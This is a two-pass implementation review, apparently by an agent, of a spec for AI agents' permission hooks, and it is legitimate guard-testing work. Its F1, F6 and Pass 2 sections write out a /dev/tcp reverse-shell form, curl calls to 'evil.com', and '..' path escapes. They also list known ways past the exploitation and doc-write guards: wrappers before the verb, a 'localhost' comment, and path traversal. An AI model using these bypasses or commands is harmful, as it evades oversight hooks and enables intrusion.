# Review: `claude/docs/SPEC.md` (first whole-component live spec) — implementation check

> **Status:** active · **Owner:** `analyst` · **Tracks:** —

## Scope & verdict

Reviewed `claude/docs/SPEC.md` (new, uncommitted) and the one-line pointer added to `claude/AGENTS.md`, against the shipped files of `claude/` as they stand in the working tree. Baseline is the code itself, not any plan. Root `AGENTS.md` (live-spec close, step 3) and root `REVIEW.md` apply, so I checked these:

- The inventory was built from every shipped file (`git ls-files claude/`), not from a log window.
- Every absolute word was checked over the whole component.
- Every fact stated twice was checked in each copy: `claude/AGENTS.md`, `claude/README.md`, hook headers.
- The spec states no change history, and facts that live elsewhere are cited.

Not reviewed: other sessions' uncommitted work (`cpg/`, `docs/`, `coordination-graph-guard.md`).

**Verdict: needs changes.** The spec is accurate on most of what it asserts. I found one overstated security-guard contract (F1), one wrong attribution in the audit table (F2) and one claim that is false in the tree today (F3). Each is a small edit. The two code defects the author reported are both real, and the spec states both correctly (see "Author-reported defects").

CPG: considered, not relevant — shell/Markdown/Python-script component with no loaded `cpg_claude` graph; verified by running the scripts.

## Method (what I ran)

- Fed synthetic hook JSON to the real scripts: 3 doc-write wrappers (`analyst`, `cobb`, `qa-engineer`), `coder`'s deny-list wrapper (spot-compared with `tdd-engineer`'s), `guard-repo-writes.sh`, `guard-destructive-ops.sh`, `guard-broad-bash.sh`, `guard-exploitation-approval.sh` and `guard-agent-dispatch.sh`.
- Ran `inject-playbook.sh` against a throwaway `XDG_STATE_HOME`.
- Ran `sync-persona.sh` on a copy of `claude/devops/` in the scratchpad, never in the real tree.
- Read `selectors.tsv`, `ensure-environment.sh`, `audit-team.sh`, all 13 frontmatters, `.claude/settings.json`, `seed_agent_team.sh`, `kb-files.txt`, `kb-claim-manifest.json` keys, and `coordgraph lint` (`cmd_lint`, `lint.py`).
- Suites run: `test-inject-playbook.sh` (26 cells, 0 failed), `check-coverage.py` (green), `check-mapping.py` (green), `check-teco-playbooks.py` (green), `coordgraph-hook-registered-selftest.sh` (57 cases agree), and the five `cobb/scripts/*_selftest.py` (all pass).
- Not run: `test-ensure-environment.sh` (needs Docker), and every `--mutants` form. The spec's §12.2 claims for those rest on their headers, not on a run.
- `audit-team.sh` ran: FAIL on check 7 (home paths in `cpg/` files) and check 13 (`falkor-chat/docs/BACKLOG.md:169`). Both are outside `claude/`, which matches the spec's own caveat. All per-agent checks, 4–6, 8–12, 14–16 pass.

## Findings

### F1 — blocker: §4.3 overstates what the exploitation guard asks on (verified)

§4.3 item 3 says it asks on "a `/dev/tcp/` redirection". The script requires `/dev/tcp/` **and** `>&` or `<&` (`security-expert/hooks/guard-exploitation-approval.sh`, the `DEVTCP`/`REDIROP` branch). I ran three redirect forms through the real script:

| Command | Result |
|---|---|
| `exec 3<>/dev/tcp/h/80` | no decision |
| `echo x > /dev/tcp/h/80` | no decision |
| `cat </dev/tcp/h/80` | no decision |

This is the security-relevant guard, and a reader will take the sentence as coverage of the whole technique. Related gaps in the same section:

- Item 4 says "at the start of a command". That is accurate, and it means `sudo curl x.com`, `env curl x.com`, `timeout 5 curl x.com`, `A=1 curl x.com` and `bash -c 'curl x.com'` also ask nothing (all verified). §4.1 states its own misses; §4.3 states none.
- Item 1 matches the tool name anywhere in the text. `grep -r hashcat docs` and `echo hi # nmap` both ask. §4.1 says a mention in an argument asks; §4.3 does not.
- Item 4's local marker is also matched anywhere in the text, so any later `localhost` exempts the whole command, e.g. `curl evil.com # localhost`. The spec says "shows no `localhost`…", which is true but invites a stricter reading.

**Fix:** say "a `/dev/tcp/` path together with `>&` or `<&`". Add one sentence of known misses: a bare `/dev/tcp/` redirect, a wrapper before the verb, and a marker anywhere in the text. Do not fix the guard in this change (code fix, `cobb`/`security-expert` follow-up).

### F2 — major: §12.1 attributes check 13 to the graph; it is file-only (verified)

§12.1 says "Checks 13 and 14 read the shared coordination graph". `coordgraph lint` (`coordination-graph/coordgraph/cli.py:cmd_lint` → `lint.py:lint_repo`) reads backlog and ledger files and the work-item registry through `identity.py`. Neither module imports a graph client. Only check 14 (`kb-status`) reads the shared mirror. The audit also records `kb-status` as a NOTE when the graph is unreachable, but lint as a FAIL or pass.

**Fix:** "Check 14 reads the shared coordination graph; check 13 reads files only." The following sentence, that 7 and 13 cover the whole repository, is correct: I saw both fail for reasons outside `claude/`.

### F3 — major: §2.4 "holds a copy" is false in the committed tree (verified, reproduces the author's `sync-persona.sh` claim)

`devops.md` lines 43–46 (the `> Beyond this file, the whole team's distilled knowledge base…` paragraph) sit **inside** `SHARED-PERSONA:BEGIN/END` (lines 14–99). They are absent from `devops-persona.md`. Running `sync-persona.sh` on a copy of the pair deleted exactly those four lines (`diff` shows `43,46d42`), so the claimed defect is real and live:

- The sync is destructive on the next run, and the tree is already out of step with the persona.
- Nothing detects it. `audit-team.sh` has no persona check, and a `git grep` for `sync-persona` finds no caller (script, README, kaizen history).
- The paragraph is Claude-only (`ws:agent-team` does not exist for OpenCode's `tank`), so its home is **outside** the markers.

The spec's mechanism sentence is correct: "It does not merge: text added inside the span by hand is removed. Nothing runs it or checks the two copies automatically." But "`devops.md` holds a copy" is wrong today, and §2.4 never says the two differ.

**Fix, in this order:**
1. Owner (`cobb`/`devops`): move the paragraph below `SHARED-PERSONA:END` and run the sync. Then "holds a copy" is true and the spec needs no edit.
2. Failing that, name the live drift in §2.4. Say so in `devops/kaizen/plan.md` either way: I found no item covering this defect.

### F4 — minor: §6.4 "The frontmatter command ends in `|| true`" is true of one of two entries (verified)

`teco.md` line 30 (the `PreToolUse` command) ends in `|| true`. Line 16 (the `SessionStart` `compact|clear` entry) does not. The wrapper itself ends `exit 0` and runs the core as a child, so fail-open still holds. **Fix:** "the `PreToolUse` command ends in `|| true`; the wrapper exits 0 and runs the core as a child".

### F5 — minor: §2.3 describes `settings.json` incompletely (verified)

`.claude/settings.json` also carries `permissions.allow: Bash, Edit(**), mcp__cypher__query` and the ask rule `Edit(**/docs/BACKLOG.md)`. The spec's "`permissions.ask` entries for destructive command shapes" omits the BACKLOG rule, which is not a command shape. It also omits the allow rules. In this repository the allow rules decide what a guard's **none** outcome means (§3's "the normal permission flow decides" is, here, allow), and the BACKLOG ask is why `docs/BACKLOG.md` sits in the §3.2 deny list. **Fix:** one clause naming both.

### F6 — minor: the §3.2 matching limit is stated only in one direction

§3.1 shows `..` entering an allowed directory and leaving it, and I verified all three of its examples. §3.2 says "Matching is textual here too" without the effect. In the deny list the same property is a bypass: `/r/docs/x/../plans/a.md` returns **allow** from `coder`'s guard even though it resolves into `docs/plans/`. The opposite also holds: `/r/docs/plans/../../src/a.py` asks for a harmless path. **Fix:** one sentence, "so `..` can both evade and trigger a listed pattern".

### F7 — minor: §11.2 and the kept-raw-entries rule

"then deletes the document" is the skill's default. `skills/agent-maintenance/SKILL.md` §5 step 1 also tells a pass to skip ids in `kb-claim-manifest.json` `_dispositioned_raw_*`, which hold distillations 3–6, deliberately not deleted under a standing user decision. The spec mentions the manifest only as "frozen for claim tracking". **Fix:** add "a pass skips the ids it lists (SKILL §5 step 1)".

### F8 — minor: inventory and restatement (every shipped file, via `git ls-files claude/`)

- Shipped but unnamed in §1 or the body: `claude/cobb/scripts/pwq-kb-manifest.json`, `claude/cobb/scripts/fixtures/`, `claude/teco/checks/mapping.tsv` and `sentences.py` (the data behind check-mapping). All are minor data files; one clause under §11.3 and §12.2 closes them.
- §1's row "Knowledge bases | `claude/<name>/*.md` beside the definition" also matches the definitions themselves, `devops-persona.md` and `cobb/TESTING.md`. Name the 12 registered files by pointing at `coordination-graph/kb-files.txt`.
- §2.2 (symlink deployment) restates `claude/README.md` "Deployment" and `audit-team.sh` check 2. Cite and shorten.
- §§3–5 now duplicate the "Hook machinery" section of the always-loaded `claude/AGENTS.md`. I checked both copies against the scripts and they agree today (six wrappers on the doc core, five using `ask` and one `pass`, the two orchestrators on the repo core, the same pair on the broad cores, `ask`-only destructive and dispatch cores). The context-file convention (root `AGENTS.md`) wants one home, so a follow-up should shrink the `AGENTS.md` section to a citation of this spec. Do that at the feature close, not in this change.
- README's Deployment hooks list omits `security-expert`. That is a README defect; the spec is right.

### F9 — nit

§3 says "every guard exits 0". Run with no arguments, `guard-doc-writes.sh` and `guard-agent-dispatch.sh` exit 1 (`${1:?usage}`). That is misuse only, but the absolute word is not strictly true. Write "every hook invocation exits 0".

## Author-reported defects

| Claim | Result | Does the spec state it correctly? |
|---|---|---|
| `sync-persona.sh` deletes a live paragraph | **Confirmed** (F3). A run on a copy deletes `devops.md` lines 43–46. | Mechanism yes; the live drift and the "holds a copy" sentence no. |
| The doc-write guard allows `..` path escapes | **Confirmed.** `docs/reviews/../../src/a.py`, `/tmp/../etc/passwd` and an absolute-prefixed variant each returned `allow` from the `analyst` wrapper. Same core serves 6 wrappers. | Yes: §3.1 "Limit". Impact is limited because `allow` does not outrank settings rules. Direction for the deny list: F6. |
| `guard-repo-writes.sh` resists `..` and symlinks | **Confirmed** (my test, outside `/tmp`): `../x`, `sub/../../x`, a symlink to an outside directory and `/etc/x` all ask; `.git/config` asks; `a/b.py` resolves against `cwd` and allows. | Yes (§3.3). |

## What's solid (each verified by running or reading the code)

- **§2.1:**
  - the 13 agents and their `tools:` lines (exactly six have one);
  - `permissionMode: acceptEdits` on all 13;
  - no `model:` key anywhere (frontmatter keys in use are exactly `name`, `description`, `permissionMode`, `tools`, `hooks`);
  - the per-agent Write/Edit and Bash guard table, including `frontend-engineer` with none.
- **§3.1:** the doc-write allow lists match the wrappers, including cobb's full list and its "not on it" examples (`guard-doc-writes.sh`, `check-teco-playbooks.py` and `selectors.tsv` ask; `claude/scripts/x.md` and `claude/docs/SPEC.md` allow via `claude/*/*.md`). `qa-engineer` passes on mismatch (no output).
- **§3.2:** the deny list is identical for `coder` and `tdd-engineer`, and a non-listed path outside the repository (`/etc/passwd`) allows.
- **§4.1–4.2:** each listed destructive form asks. `rm -rf`, `git reset`, `git push --force`, `docker rm x -f` and `docker volume remove x` are indeed not matched. `guard-broad-bash.sh` allows on garbage input.
- **§5:** a missing or empty `subagent_type` asks; anything else exits silently.
- **§6:**
  - `selectors.tsv` rows and conforming tokens;
  - bounds 3, 4, 9,000 and 40;
  - state path;
  - fail-open;
  - the first call denied, a second and third passing with no transcript.
- **§7:** the table and the "never stops, restarts or rebuilds" claim match `ensure-environment.sh`.
- **§8–§9:** the commit-authority table matches `claude/AGENTS.md` and `tico.md`. The eight prompts told to read `REVIEW.md` are exactly the eight whose files mention it. The `teco` roster (`seed_agent_team.sh` creates the Agent nodes from its own list) is correct.
- **§10:** the ledger columns, including `Item`/`Needs` (`coordination-graph/docs/FORMATS.md`).
- **§12.1:** checks 1–12 and 14–16 match their audit code.
- **§12.2:** "the guards have no committed test suite" holds; an unfiltered `git grep` for the guard script names in test files found nothing.
- **Absolute words checked and holding:** every agent sets `acceptEdits`; no agent pins a model; no guard answers `deny`; destructive core "never allows"; "there is no install script" (the only `ln -s` in `claude/` is inside the Docker test); "nothing runs in CI" (no workflow files); `ensure-environment.sh` "never stops or restarts".
- **No change history** appears in the spec, the numbering is plain, and the header block conforms.

## Open questions

1. F3: does the owner prefer moving the Claude-only paragraph out of the span (my recommendation) or putting it in `devops-persona.md`? The latter would put an `ws:agent-team` pointer into the text OpenCode's `tank` reads live.
2. F1 and F3 are code/content defects. Should they be routed as backlog items (to `cobb`, and `security-expert` for the guard) before the close, or recorded in the spec as known limits only?

### Proposed REVIEW.md lines

Target: root `REVIEW.md`, heading "Always check", one addition. Source: F1 (a spec sentence naming a command shape that the real guard matches only conjunctively). It extends the existing line on live-spec descriptions of a validator or guard, which covers record fields but not command-text patterns. No prune is proposed: nothing in that file is now enforced elsewhere.

- A live spec's description of a command-text or path-pattern guard lists each shape it matches. Check every listed shape by feeding the real script one planted positive per syntactic form (a bare redirect, a wrapper before the verb, the token inside an argument or comment) and one near-miss; a sentence that names the shape but not the regex's conjunction is a finding.

## Pass 2

Re-checked the revised `claude/docs/SPEC.md` (4,186 words) by running the scripts again, not from the author's report. Suites were not re-run, because no script changed (`git status` shows only the spec, `AGENTS.md` and the other sessions' files).

**Verdict: approve with suggestions.** All nine pass-1 findings are fixed except as noted. One new minor (N1) and two nits remain, none of which blocks the close.

### Dispositions

| Finding | Disposition | Evidence rechecked |
|---|---|---|
| F1 blocker, §4.3 | Fixed. Item 3 now reads "`/dev/tcp/` together with `>&` or `<&`", and a "Known misses" paragraph was added. | Re-ran all of it: the three bare `/dev/tcp/` forms ask nothing and `bash -i >& /dev/tcp/h/1` asks; `sudo`/`env`/`timeout 5`/`A=1`/`bash -c` + `curl` ask nothing; `echo hi # nmap` asks; `curl evil.com # localhost` asks nothing, and `curl evil.com` asks. |
| F2, §12.1 | Fixed. Check 14 reads the graph; check 13 reads files and the registry. | `cmd_lint` → `lint_repo`; `lint.py` and `identity.py` import no graph client. |
| F3, §2.4 | Fixed by disclosure. "Is meant to hold a copy" plus a **Known drift** paragraph. The defect itself is still open, which is the owner's call (pass-1 open question 2). | The sync run on a copy still deletes `devops.md` lines 43–46. |
| F4, §6.4 | Fixed. | `teco.md` line 30 has `|| true`; line 16 (SessionStart) does not. |
| F5, §2.3 | Fixed. The ask rule for `Edit(**/docs/BACKLOG.md)` and the allow rules are now stated. | Matches `.claude/settings.json`. The claim that a guard's `none` "resolves to allow" in this repo is inferred from the `Edit(**)` and `Bash` allow rules and not live-probed. |
| F6, §3.2 | Fixed, both directions. | `/r/docs/x/../plans/a.md` returns allow and `/r/docs/plans/../../src/a.py` returns ask from `coder`'s wrapper. |
| F7, §11.3 | Fixed. The `_dispositioned_raw_*` ids and the SKILL §5 step 1 skip rule are now stated. | Manifest keys and the SKILL text read. |
| F8 | Fixed. The KB row now points at `kb-files.txt`, the §2.2 deployment text is shortened and cited, and the data files are named. | `pwq-kb-manifest.json` keys are `pin`, `migratedOn`, `units`, `waivedSpans`, consistent with "pinned source revision and claim units". The `AGENTS.md` duplication of §§3–5 remains and is left to the feature close, as pass 1 said. |
| F9, §3 | Partly fixed; see N1. | |

### New findings

**N1 (minor, verified): the F9 fix lists the wrong bare-run exits.** §3 says that bare, "`guard-doc-writes.sh` and `guard-agent-dispatch.sh` exit 1". Run with no input and no arguments, **`guard-broad-write.sh` also exits 1** (its `${1:?}`/`${2:?}` usage guards). `guard-repo-writes.sh`, `guard-destructive-ops.sh`, `guard-broad-bash.sh` and `inject-playbook.sh` exit 0. This is the same absolute-word defect F9 raised, left one script short. **Fix:** name all three, or say "the three guards that take required arguments exit 1 when run without them".

**N2 (nit): time-bound wording in §2.4.** "**Known drift:** the two differ today" and "Running the script on a copy … deleted exactly those four lines" are an observation, not a contract. They go stale the day the owner moves the paragraph, and then the live spec contradicts the tree. No change history is present: a grep for dates, "now", "since", "previously" and "fixed" finds only the unrelated "since its last delivery" in §6.3. Still, this paragraph needs its own owner's trigger: drop it when F3's code fix lands, and record that in whichever backlog or kaizen item carries the defect.

**N3 (nit): §1 vs `kb-files.txt`.** The Knowledge bases row now points at the registry, which also lists the seven teco playbooks. That overlaps the Teco playbooks row. Say "the agents' knowledge-base files registered in…".

### Same-revision fixes against each other

The §3 limit text, the §3.1 limit paragraph and the new §3.2 sentence agree on the same property (textual matching) and do not contradict §3.3 ("`..` and symlinks cannot escape"). The §2.3 "none resolves to allow" statement and the §3 definition of **none** are consistent. The §4.3 known-misses paragraph is consistent with the §4 intro ("pattern matches, not a sandbox"). §12.1 and the manifest wording in §11.3 do not touch the same facts. Unchanged lines: I re-read §§5–10 against the code and found no carried-over contradiction. Growth is new scope (a known-limits paragraph per finding), which is expected for a first spec, and it restates no history.

### Proposed REVIEW.md lines

Unchanged from pass 1: the one addition to root `REVIEW.md`, "Always check", on command-text and path-pattern guard descriptions in a live spec. N1 supports it (a spec's list of which scripts exit non-zero is the same class: the enumerating sentence was checked for two of three). No prune.
